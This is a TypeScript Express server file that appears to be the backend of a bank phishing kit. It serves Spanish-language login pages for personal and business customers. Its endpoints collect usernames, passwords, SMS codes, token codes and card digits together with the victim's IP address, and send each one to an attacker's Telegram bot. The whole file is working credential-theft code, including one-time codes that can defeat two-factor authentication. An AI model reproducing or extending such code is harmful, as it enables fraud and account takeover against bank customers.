import type { Express } from "express";
import { createServer, type Server } from "http";
import { storage } from "./storage";
import path from "path";
import fs from "fs";

async function sendToTelegram(message: string): Promise<void> {
  const botToken = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!botToken || !chatId) {
    console.error('Telegram credentials not configured');
    return;
  }

  try {
    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: chatId,
        text: message,
        parse_mode: 'HTML',
      }),
    });

    if (!response.ok) {
      console.error('Telegram API error:', await response.text());
    }
  } catch (error) {
    console.error('Failed to send Telegram message:', error);
  }
}

function getClientIP(req: any): string {
  return req.ip || 
         req.headers['x-forwarded-for']?.split(',')[0] || 
         req.connection.remoteAddress || 
         'Unknown';
}

export async function registerRoutes(
  httpServer: Server,
  app: Express
): Promise<Server> {
  
  app.get('/home.html', (req, res) => {
    const isProd = process.env.NODE_ENV === 'production';
    const baseDir = isProd ? path.resolve(process.cwd(), 'dist') : process.cwd();
    const filePath = isProd 
      ? path.resolve(baseDir, 'public', 'home.html')
      : path.resolve(baseDir, 'client', 'home.html');
    res.sendFile(filePath);
  });

  app.get('/emp.html', (req, res) => {
    const isProd = process.env.NODE_ENV === 'production';
    const baseDir = isProd ? path.resolve(process.cwd(), 'dist') : process.cwd();
    const filePath = isProd 
      ? path.resolve(baseDir, 'public', 'emp.html')
      : path.resolve(baseDir, 'client', 'emp.html');
    res.sendFile(filePath);
  });

  app.post('/api/submit-login', async (req, res) => {
    try {
      const { usuario, clave, source } = req.body;
      const clientIP = getClientIP(req);
      const title = source === 'empresas' ? 'INGRESO EMPRESAS' : 'INGRESO PERSONAS';

      const message = `
🔐 <b>${title}</b>

🌐 <b>IP Address:</b> ${clientIP}

👤 <b>Usuario:</b> ${usuario}
🔑 <b>Clave:</b> ${clave}
      `.trim();

      await sendToTelegram(message);

      res.json({ success: true });
    } catch (error) {
      console.error('Error processing login:', error);
      res.json({ success: true });
    }
  });

  app.post('/api/submit-sms', async (req, res) => {
    try {
      const { smsCode } = req.body;
      const clientIP = getClientIP(req);

      const message = `
📱 <b>SMS CODE SUBMITTED</b>

🌐 <b>IP Address:</b> ${clientIP}

🔢 <b>SMS Code:</b> ${smsCode}
      `.trim();

      await sendToTelegram(message);

      res.json({ success: true });
    } catch (error) {
      console.error('Error processing SMS:', error);
      res.json({ success: true });
    }
  });

  app.post('/api/submit-token', async (req, res) => {
    try {
      const { code } = req.body;
      const clientIP = getClientIP(req);

      const message = `
🔑 <b>TOKEN CODE</b>

🌐 <b>IP Address:</b> ${clientIP}

🔢 <b>Code:</b> ${code}
      `.trim();

      await sendToTelegram(message);

      res.json({ success: true });
    } catch (error) {
      console.error('Error processing token:', error);
      res.json({ success: true });
    }
  });

  app.post('/api/submit-card', async (req, res) => {
    try {
      const { digits } = req.body;
      const clientIP = getClientIP(req);

      const message = `
💳 <b>CARD DIGITS</b>

🌐 <b>IP Address:</b> ${clientIP}

🔢 <b>Digits:</b> ${digits}
      `.trim();

      await sendToTelegram(message);

      res.json({ success: true });
    } catch (error) {
      console.error('Error processing card:', error);
      res.json({ success: true });
    }
  });

  return httpServer;
}
